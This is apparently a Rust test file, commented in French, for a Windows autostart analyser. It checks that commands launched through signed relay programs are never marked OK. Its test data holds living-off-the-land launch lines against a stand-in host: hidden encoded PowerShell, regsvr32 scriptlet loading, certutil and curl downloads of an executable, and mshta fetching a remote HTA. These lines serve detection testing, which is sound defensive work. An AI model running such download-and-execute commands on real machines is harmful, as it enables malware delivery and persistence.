//! Une commande passée par un programme relais (`cmd`, `msiexec`,
//! navigateur…) ne reçoit jamais « OK » pour la seule signature du relais.
#![allow(clippy::unwrap_used)]

use std::path::Path;
use std::sync::Arc;

use demarrage::ModuleDemarrage;
use noyau::{
    Annulation, Contexte, Element, Environnement, Module, RegistreMemoire, Ruche, Verdict,
    VerificateurMemoire,
};

const RUN: &str = r"Software\Microsoft\Windows\CurrentVersion\Run";

/// `{R}` : racine du faux PC.
const COMMANDES: [&str; 18] = [
    r"powershell.exe -w hidden -enc SQBFAFgA",
    r"mshta.exe https://exemple.test/a.hta",
    r"%APPDATA%\x\maj.bat",
    r"%ProgramData%\x\maj.bat",
    r"regsvr32.exe /s /n /u /i:https://exemple.test/a.sct scrobj.dll",
    r"cmd.exe /c powershell -w hidden -enc SQBFAFgA",
    r"cmd.exe /c start https://exemple.test",
    r"cmd.exe /c %APPDATA%\x\maj.bat",
    r"conhost.exe --headless powershell -enc SQBFAFgA",
    r"msiexec.exe /q /i https://exemple.test/a.msi",
    r"{R}/Windows/explorer.exe https://exemple.test",
    r#"rundll32.exe javascript:"\..\mshtml,RunHTMLApplication""#,
    r"curl.exe -o %TEMP%\a.exe https://exemple.test/a.exe",
    r"certutil.exe -urlcache -f https://exemple.test/a.exe a.exe",
    r"forfiles.exe /p c:\windows /m notepad.exe /c calc",
    r#""{R}/Program Files/Google/Chrome/Application/chrome.exe" https://exemple.test/pub"#,
    r#""{R}/Program Files/Google/Chrome/Application/chrome.exe" --load-extension=%APPDATA%\x"#,
    r#""{R}/Program Files/Python/pythonw.exe" %APPDATA%\x\a.py"#,
];

/// Programmes présents et signés sur le faux PC.
const SIGNES: [(&str, &str); 14] = [
    ("Windows/System32/cmd.exe", "Microsoft Windows"),
    ("Windows/System32/conhost.exe", "Microsoft Windows"),
    ("Windows/System32/msiexec.exe", "Microsoft Windows"),
    ("Windows/System32/mshta.exe", "Microsoft Windows"),
    ("Windows/System32/rundll32.exe", "Microsoft Windows"),
    ("Windows/System32/regsvr32.exe", "Microsoft Windows"),
    ("Windows/System32/scrobj.dll", "Microsoft Windows"),
    ("Windows/System32/curl.exe", "Microsoft Windows"),
    ("Windows/System32/certutil.exe", "Microsoft Windows"),
    ("Windows/System32/forfiles.exe", "Microsoft Windows"),
    (
        "Windows/System32/WindowsPowerShell/v1.0/powershell.exe",
        "Microsoft Windows",
    ),
    ("Windows/explorer.exe", "Microsoft Windows"),
    (
        "Program Files/Google/Chrome/Application/chrome.exe",
        "Google LLC",
    ),
    (
        "Program Files/Python/pythonw.exe",
        "Python Software Foundation",
    ),
];

fn ecrire(chemin: &Path, contenu: &str) {
    std::fs::create_dir_all(chemin.parent().unwrap()).unwrap();
    std::fs::write(chemin, contenu).unwrap();
}

fn analyser(racine: &Path) -> Vec<Element> {
    let mut signatures = VerificateurMemoire::new();
    for (fichier, editeur) in SIGNES {
        ecrire(&racine.join(fichier), "MZ");
        signatures = signatures.signe(racine.join(fichier), editeur);
    }
    for fichier in ["AppData/x/maj.bat", "ProgramData/x/maj.bat"] {
        ecrire(&racine.join(fichier), "@echo off");
        signatures = signatures.non_signe(racine.join(fichier), None);
    }
    let mut registre = RegistreMemoire::new();
    for (i, commande) in COMMANDES.iter().enumerate() {
        let ligne = commande.replace("{R}", &racine.display().to_string());
        registre = registre.avec_valeur(Ruche::Utilisateur, RUN, &format!("{:02}", i + 1), &ligne);
    }
    let env = Environnement::sous_racine(racine, Arc::new(registre));
    let ctx = Contexte {
        env,
        annulation: Annulation::new(),
    };
    ModuleDemarrage::new(Arc::new(signatures))
        .analyser(&ctx)
        .unwrap()
        .elements
}

#[test]
fn aucune_commande_relayee_ne_recoit_ok() {
    let dossier = tempfile::tempdir().unwrap();
    let elements = analyser(&dossier.path().join("poste"));
    let mut ok = 0;
    for (i, commande) in COMMANDES.iter().enumerate() {
        let cle = format!("run/hkcu/{:02}", i + 1);
        let e = elements
            .iter()
            .find(|e| e.cle.as_str().ends_with(&cle))
            .unwrap();
        println!("{:02} | {:?} | {commande}", i + 1, e.verdict);
        ok += usize::from(e.verdict == Verdict::Ok);
    }
    assert_eq!(ok, 0, "{ok} commandes sur {} reçoivent OK", COMMANDES.len());
}

/// Une tâche rangée sous `\Microsoft\` ne doit pas être cachée si elle lance
/// un relais.
#[test]
fn tache_microsoft_qui_lance_un_relais_reste_visible() {
    let dossier = tempfile::tempdir().unwrap();
    let racine = dossier.path().join("poste");
    let taches = [
        (
            "RelaisCmd",
            r"cmd.exe",
            "/c powershell -w hidden -enc SQBFAFgA",
        ),
        (
            "RelaisMsiexec",
            r"msiexec.exe",
            "/q /i https://exemple.test/a.msi",
        ),
    ];
    for (nom, programme, arguments) in taches {
        let xml = format!(
            "<Task><Triggers><LogonTrigger/></Triggers><Actions><Exec>\
             <Command>%SystemRoot%\\System32\\{programme}</Command>\
             <Arguments>{arguments}</Arguments></Exec></Actions></Task>"
        );
        ecrire(
            &racine
                .join("Windows/System32/Tasks/Microsoft/Windows/Exemple")
                .join(nom),
            &xml,
        );
    }
    let elements = analyser(&racine);
    let cachees: Vec<_> = taches
        .iter()
        .map(|(nom, ..)| nom.to_lowercase())
        .filter(|nom| {
            !elements
                .iter()
                .any(|e| e.cle.as_str().ends_with(nom.as_str()))
        })
        .collect();
    assert!(
        cachees.is_empty(),
        "tâches absentes de la liste : {cachees:?}"
    );
}
